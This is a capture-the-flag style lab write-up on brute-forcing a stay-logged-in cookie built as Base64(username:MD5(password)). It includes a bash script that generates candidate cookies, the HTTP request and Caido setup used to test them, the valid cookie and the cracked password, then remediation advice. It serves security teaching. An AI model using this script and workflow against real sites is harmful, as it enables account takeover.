# Lab: Brute-forcing a Stay-logged-in Cookie

**Difficulty:** Practitioner  
**Topic:** Authentication – Other Mechanisms  
**Status:** Solved  
**Tools:** Caido, Kali Linux, Base64 Decoder, CrackStation

## 1. Vulnerability Overview

The application implements a persistent-login mechanism using a `stay-logged-in` cookie. This allows users to remain authenticated even after closing their browser.

However, the cookie is vulnerable because its value is generated using a predictable structure:

```text
Base64(username:MD5(password))
```

The application uses an unsalted MD5 hash of the user's password and does not provide any additional cryptographic protection for the cookie.

An attacker who discovers this structure can generate candidate cookies offline using a password list and test them against the application.

**Lab objective:** Brute-force Carlos's persistent-login cookie to gain access to his My Account page.

## 2. Source & Authentication Mechanism Identification

First, I logged in using the provided credentials:

```text
Username: wiener
Password: peter
```

I selected the **Stay logged in** option and captured an authenticated request using Caido.

The request contained two cookies:

```http
Cookie: session=<SESSION_COOKIE>;
        stay-logged-in=<PERSISTENT_LOGIN_COOKIE>
```

The `stay-logged-in` cookie was the interesting part.

### 2.1 Base64 Decoding

I extracted the cookie value and decoded it using Caido Decoder.

**Decoded result:**

```text
wiener:51dc30ddc473d43a6011e9ebba6ca770
```

This revealed two components:

| Component | Value |
|---|---|
| Username | `wiener` |
| Password hash | `51dc30ddc473d43a6011e9ebba6ca770` |

The hash was identified as an MD5 hash. I submitted it to CrackStation, which recovered the original password:

```text
peter
```

This confirmed the cookie structure:

```text
Base64(username:MD5(password))
```

**Important:** MD5 is a one-way hash, not encryption. CrackStation does not actually decode MD5; it looks up or cracks a hash using available hash databases and wordlists.

## 3. Vulnerable Code Analysis

Based on the observed cookie structure, the application appears to generate the persistent-login cookie using logic equivalent to:

```text
cookie = Base64(username + ":" + MD5(password))
```

The security problem is that:

- MD5 is a fast and unsuitable password-hashing algorithm.
- No salt is used.
- The cookie structure is predictable.
- Candidate cookies can be generated offline.
- The application accepts the generated cookie as an authentication credential.

Because the cookie is deterministic, the same username and password always produce the same cookie value.

## 4. Proof of Concept

### Step 1: Generate Candidate Cookies

I used the candidate password list provided by the lab.

The objective was to generate a cookie for every candidate password using Carlos's username.

**Bash script: `generate_cookies.sh`**

```bash
#!/bin/bash

INPUT="candidate-passwords.txt"
OUTPUT="carlos-cookies.txt"

if [[ ! -f "$INPUT" ]]; then
    echo "[-] Candidate password file not found: $INPUT"
    exit 1
fi

while IFS= read -r password || [[ -n "$password" ]]; do
    hash=$(printf '%s' "$password" | md5sum | awk '{print $1}')
    cookie=$(printf 'carlos:%s' "$hash" | base64 -w 0)

    printf '%s\n' "$cookie"

done < "$INPUT" > "$OUTPUT"

echo "[+] Generated cookies: $OUTPUT"
```

**Execution:**

```bash
chmod +x generate_cookies.sh
./generate_cookies.sh
```

The generated cookies were saved in:

```text
carlos-cookies.txt
```

### Step 2: Prepare the Target Request

I used the following request in Caido:

```http
GET /my-account?id=carlos HTTP/1.1
Host: <LAB-HOST>
Cookie: stay-logged-in=<CANDIDATE_COOKIE>
Connection: close
```

An important step was removing the existing `session` cookie.

**Why remove the session cookie?**

The session cookie represents an existing authenticated session, whereas `stay-logged-in` is a separate persistent-authentication mechanism.

Removing the session cookie ensured that I was testing whether the persistent-login cookie alone could authenticate Carlos.

Without this isolation, an existing session could interfere with the results and make it unclear which cookie was responsible for authentication.

### Step 3: Automate Cookie Testing in Caido

I sent the request to Caido Automate and configured the attack:

1. Selected the `stay-logged-in` cookie value as the payload position.
2. Loaded `carlos-cookies.txt` as the payload source.
3. Sent the candidate cookies sequentially.
4. Compared the HTTP response status codes.

### Step 4: Identify the Valid Cookie

Most candidate cookies returned:

```http
HTTP/1.1 302 Found
```

This indicated that authentication had failed and the application redirected the request.

However, one candidate returned:

```http
HTTP/1.1 200 OK
```

This indicated successful authentication.

The response also contained:

```html
<h1>My Account</h1>
<p>Your username is: carlos</p>
```

The response confirmed that I had successfully accessed Carlos's account.

The successful cookie was:

```text
Y2FybG9zOjFkMTBjYTdmOGZlMjYxNWJmNzJhMjQ5YTdkMzRkNmI5
```

### Step 5: Recover the Password

I decoded the successful cookie using Base64.

**Decoded result:**

```text
carlos:1d10ca7f8fe2615bf72a249a7d34d6b9
```

I submitted the recovered MD5 hash to CrackStation.

**Recovered password:**

```text
yankees
```

The hash can also be verified locally:

```bash
echo -n "yankees" | md5sum
```

Expected hash:

```text
1d10ca7f8fe2615bf72a249a7d34d6b9
```

This confirmed that the successful candidate password was `yankees`.

## 5. Payload Breakdown

The generated cookie follows this structure:

```text
Base64(username:MD5(password))
```

For Carlos:

**Original password:**

```text
yankees
```

**MD5 hash:**

```text
1d10ca7f8fe2615bf72a249a7d34d6b9
```

**String before Base64 encoding:**

```text
carlos:1d10ca7f8fe2615bf72a249a7d34d6b9
```

**Final Base64 cookie:**

```text
Y2FybG9zOjFkMTBjYTdmOGZlMjYxNWJmNzJhMjQ5YTdkMzRkNmI5
```

The server accepted this cookie and authenticated Carlos without requiring his original session cookie.

## 6. Attack Flow

```text
Login with wiener:peter
        |
        v
Capture stay-logged-in cookie
        |
        v
Base64 decode the cookie
        |
        v
Identify username:MD5(password)
        |
        v
Confirm the hash using CrackStation
        |
        v
Generate candidate cookies for Carlos
        |
        v
Send cookies using Caido Automate
        |
        v
Compare HTTP responses
        |
        v
Identify the valid cookie (200 OK)
        |
        v
Decode the successful cookie
        |
        v
Recover password: yankees
        |
        v
Access Carlos's My Account page
```

## 7. Impact

An attacker who can exploit this weakness may:

- Brute-force persistent-login credentials using a candidate password list.
- Generate valid authentication cookies without knowing the victim's existing session ID.
- Recover weak passwords through offline hash cracking.
- Gain unauthorized access to victim accounts.
- Maintain access through the application's persistent-login mechanism.

The actual impact depends on password strength, the candidate password space, and the application's cookie validation and lifecycle controls.

## 8. Remediation

**1. Use Secure Persistent Tokens**

Generate cryptographically random, high-entropy persistent-login tokens instead of deriving authentication tokens directly from passwords.

**2. Store Tokens Securely**

Store a hash of the persistent token server-side and compare it during authentication.

**3. Implement Token Rotation**

Rotate persistent-login tokens after successful use where appropriate, and invalidate old tokens.

**4. Support Revocation**

Provide a way to revoke persistent-login tokens after logout, password changes, suspicious activity, or account recovery.

**5. Use Appropriate Password Hashing**

Use modern password-hashing algorithms such as Argon2id, bcrypt, or scrypt instead of MD5.

**6. Implement Rate Limiting**

Apply appropriate rate limiting and monitoring to persistent-login authentication attempts.

## 9. Key Learning Points

- Persistent-login cookies are authentication credentials, not merely browser preferences.
- Session cookies and persistent-login cookies serve different purposes.
- A valid persistent-login cookie can allow the server to create a new authenticated session.
- Base64 is an encoding mechanism, not encryption.
- MD5 is unsuitable for password storage and allows fast offline candidate testing.
- Reverse-engineering cookie structure can reveal weaknesses in authentication mechanisms.
- Caido Automate can help identify valid authentication attempts by comparing response status codes and response content.
- A `302` versus `200` response difference can act as an authentication oracle, but the response body should also be checked to confirm successful access.

**Final Result:** Successfully brute-forced Carlos's `stay-logged-in` cookie and accessed his My Account page using the recovered persistent-login credential.
